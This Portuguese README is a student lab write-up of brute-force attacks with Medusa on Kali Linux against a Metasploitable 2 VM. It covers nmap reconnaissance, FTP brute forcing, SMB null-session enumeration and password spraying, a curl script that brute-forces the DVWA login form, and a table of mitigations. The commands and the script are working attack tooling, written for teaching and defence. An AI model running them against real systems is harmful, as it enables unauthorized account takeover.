<h1 align="center">🔐 Ataque de Força Bruta com Medusa e Kali Linux</h1>

<p align="center">
  <img src="https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kalilinux&logoColor=white" alt="Kali Linux"/>
  <img src="https://img.shields.io/badge/Medusa-Brute_Force-E63946?style=for-the-badge" alt="Medusa"/>
  <img src="https://img.shields.io/badge/Metasploitable_2-Target-2A9D8F?style=for-the-badge" alt="Metasploitable 2"/>
  <img src="https://img.shields.io/badge/DVWA-Web_Pentest-F4A261?style=for-the-badge" alt="DVWA"/>
  <img src="https://img.shields.io/badge/Status-Concluído-success?style=for-the-badge" alt="Status"/>
</p>

<p align="center">
  Projeto prático de auditoria de segurança em ambiente controlado, usando a ferramenta <b>Medusa</b> no <b>Kali Linux</b> contra a máquina vulnerável <b>Metasploitable 2</b>, simulando ataques de força bruta em FTP, Web (DVWA) e SMB, com as respectivas medidas de mitigação.
</p>

> ⚠️ **Aviso legal:** Todos os testes foram realizados em um laboratório isolado (rede host-only), montado para fins exclusivamente educacionais. Executar estas técnicas contra sistemas sem autorização é crime.

---

## 📊 Resumo dos Resultados

| # | Cenário | Ferramenta | Serviço | Resultado |
|:-:|---|---|---|---|
| 1 | Reconhecimento | Nmap | Todos | ✅ 23 portas mapeadas |
| 2 | Força Bruta | Medusa | FTP | ✅ 4 credenciais |
| 3 | Enumeração | enum4linux | SMB | ✅ Sessão nula (sem senha) |
| 4 | Password Spraying | Medusa | SMB | ✅ Acesso ao `ADMIN$` |
| 5 | Força Bruta Web | curl (script) | DVWA | ✅ `admin:password` |
| 6 | Validação | smbclient | SMB | ✅ Shares acessados |

### 🧰 Ferramentas utilizadas
`Nmap` · `Medusa` · `enum4linux` · `smbclient` · `curl` · `VirtualBox`

---

## 📑 Índice
- [Objetivos](#-objetivos)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [Wordlists Utilizadas](#-wordlists-utilizadas)
- [1. Reconhecimento (Nmap)](#1-reconhecimento-nmap)
- [2. Força Bruta em FTP](#2-força-bruta-em-ftp)
- [3. Password Spraying em SMB](#3-password-spraying-em-smb)
- [4. Força Bruta em Formulário Web (DVWA)](#4-força-bruta-em-formulário-web-dvwa)
- [5. Validação dos Acessos](#5-validação-dos-acessos)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Conclusão](#-conclusão)
- [Referências](#-referências)

---

## 🎯 Objetivos

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Reconhecer vulnerabilidades comuns de autenticação e propor mitigações.

---

## 🖥️ Ambiente de Laboratório

| Máquina | Função | Sistema | IP |
|---|---|---|---|
| Kali Linux | Atacante | Kali Rolling | `192.168.56.104` |
| Metasploitable 2 | Alvo vulnerável | Ubuntu 8.04 | `192.168.56.105` |

- **Virtualizador:** VirtualBox
- **Rede:** Interna / Host-Only, isolando o laboratório da internet.

---

## 📝 Wordlists Utilizadas

Listas curtas e didáticas, contendo credenciais fracas comuns:

```bash
# wordlists/users.txt
msfadmin
user
postgres
root
service
admin
sys

# wordlists/pass.txt
msfadmin
user
postgres
123456
password
service
admin
batman
```

> Em cenários reais, o Kali já traz wordlists robustas em `/usr/share/wordlists/` (ex.: `rockyou.txt`).

---

## 1. Reconhecimento (Nmap)

Antes de atacar, identificamos os serviços e versões expostos no alvo.

```bash
nmap -sV -n 192.168.56.105
```

- `-sV` → detecta os serviços e suas versões · `-n` → sem resolução de DNS.

**Resultado:** diversas portas abertas, muitas rodando versões antigas e vulneráveis:

| Porta | Serviço | Versão |
|---|---|---|
| 21/tcp | FTP | vsftpd 2.3.4 |
| 22/tcp | SSH | OpenSSH 4.7p1 |
| 80/tcp | HTTP | Apache 2.2.8 (hospeda o DVWA) |
| 139,445/tcp | SMB | Samba 3.0.20 |
| 3306/tcp | MySQL | 5.0.51a |
| 5432/tcp | PostgreSQL | 8.3.x |

![Scan Nmap](images/01_nmap.png)

---

## 2. Força Bruta em FTP

Ataque de força bruta ao serviço FTP (porta 21), testando combinações de usuário e senha.

```bash
medusa -h 192.168.56.105 -U wordlists/users.txt -P wordlists/pass.txt -M ftp -t 4
```

- `-U` lista de usuários · `-P` lista de senhas · `-M ftp` módulo · `-t 4` 4 tentativas em paralelo.

**Resultado:** 4 credenciais válidas encontradas:

| Usuário | Senha |
|---|---|
| msfadmin | msfadmin |
| user | user |
| postgres | postgres |
| service | service |

![Medusa FTP](images/02_ftp.png)

---

## 3. Password Spraying em SMB

Diferente da força bruta clássica, o **password spraying** testa **uma única senha** em vários usuários, reduzindo o risco de bloqueio de conta.

**3.1 Enumeração de usuários:**
```bash
enum4linux -U 192.168.56.105
```

> 🔎 **Achado crítico:** o servidor permite **sessão nula** (`allows sessions using username '', password ''`), ou seja, foi possível **listar todos os usuários sem nenhuma credencial** — uma falha grave de configuração do SMB. Entre os usuários reais identificados: `msfadmin`, `user`, `postgres`, `service`, `root`, `sys`.

![Enumeração SMB](images/03_smb_enum.png)

**3.2 Spraying com Medusa (módulo smbnt):**
```bash
medusa -h 192.168.56.105 -U wordlists/users.txt -p "msfadmin" -M smbnt -t 4
```

- `-p` (minúsculo) → **uma senha só** contra todos os usuários da lista.

**Resultado:** acesso obtido com `msfadmin:msfadmin`, inclusive com permissão no compartilhamento administrativo:
```
ACCOUNT FOUND: [smbnt] User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

![Medusa SMB](images/04_smb_spray.png)

---

## 4. Força Bruta em Formulário Web (DVWA)

Automação de tentativas de login no módulo **Brute Force** do **DVWA**, hospedado em `http://192.168.56.105/dvwa/` (Security Level: **Low**).

Como o formulário depende de um cookie de sessão autenticado, utilizei um **script próprio com `curl`** que captura a sessão e testa cada senha da wordlist — demonstrando na prática a lógica de um ataque a formulário web:

```bash
# 1. Captura o cookie de sessão e autentica como admin
PHPSESSID=$(curl -s -i "http://192.168.56.105/dvwa/login.php" | awk -F'PHPSESSID=|;' '/Set-Cookie: PHPSESSID/{print $2; exit}')
curl -s -b "PHPSESSID=$PHPSESSID; security=low" -d "username=admin&password=password&Login=Login" "http://192.168.56.105/dvwa/login.php" >/dev/null

# 2. Testa cada senha no formulário de brute force
for p in $(cat wordlists/pass.txt); do
  r=$(curl -s -b "PHPSESSID=$PHPSESSID; security=low" "http://192.168.56.105/dvwa/vulnerabilities/brute/?username=admin&password=$p&Login=Login")
  if echo "$r" | grep -qi "Welcome to the password protected area"; then
    echo "[SUCCESS] admin : $p"
  else
    echo "[----]    admin : $p"
  fi
done
```

**Resultado:** credencial válida encontrada → `admin:password`

![Ataque DVWA](images/05_dvwa.png)

---

## 5. Validação dos Acessos

Confirmação de que as credenciais descobertas realmente concedem acesso aos recursos.

```bash
smbclient -L //192.168.56.105/ -U msfadmin%msfadmin
```

**Resultado:** autenticação bem-sucedida, listando os compartilhamentos disponíveis (`tmp`, `opt`, `ADMIN$`, `msfadmin`...).

![Validação SMB](images/06_validacao_smb.png)

> 📁 As saídas completas de cada comando estão salvas na pasta [`logs/`](logs/) como evidência.

---

## 🛡️ Medidas de Mitigação

| Vetor | Risco | Mitigação recomendada |
|---|---|---|
| **Geral** | Senhas fracas e padrão | Política de senhas fortes (tamanho mínimo, complexidade, troca periódica) |
| **Geral** | Tentativas ilimitadas de login | Bloqueio de conta após N tentativas (*account lockout*) e *rate limiting* |
| **FTP** | Tráfego e credenciais em texto puro | Substituir FTP por **SFTP/FTPS**; desativar login anônimo |
| **Web (DVWA)** | Ausência de proteção no login | **CAPTCHA**, autenticação multifator (MFA), token anti-CSRF e *delay* progressivo |
| **SMB** | Sessão nula e password spraying | Desativar sessão nula e SMBv1; restringir por firewall; monitorar logins falhos; MFA |
| **Monitoramento** | Ataques passam despercebidos | Centralizar logs (SIEM) e criar alertas para picos de falha de autenticação |

---

## ✅ Conclusão

O laboratório evidenciou como serviços legados e senhas padrão/fracas comprometem a autenticação. O **FTP** entregou quatro contas válidas; o **SMB** permitia sessão nula (enumeração sem credenciais) e caiu a um único **password spraying**, concedendo acesso administrativo; e o formulário web do **DVWA**, sem qualquer proteção, cedeu à força bruta automatizada.

Ficou claro que nenhuma dessas falhas depende de técnicas avançadas — todas exploram configuração fraca. As defesas mais eficazes são a combinação de **política de senhas fortes**, **bloqueio de tentativas**, **MFA** e a **desativação de protocolos legados** (SMBv1, FTP em texto puro), somadas a monitoramento ativo dos logs de autenticação.

---

## 📚 Referências

- [Kali Linux – Documentação Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap – Manual Oficial](https://nmap.org/book/)

---

> Projeto desenvolvido por **Edison Trajano (MisterHk)** como parte do desafio da **DIO (Digital Innovation One)**.
>
> 🤖 Documentação estruturada com o apoio do **Claude (Anthropic)**.
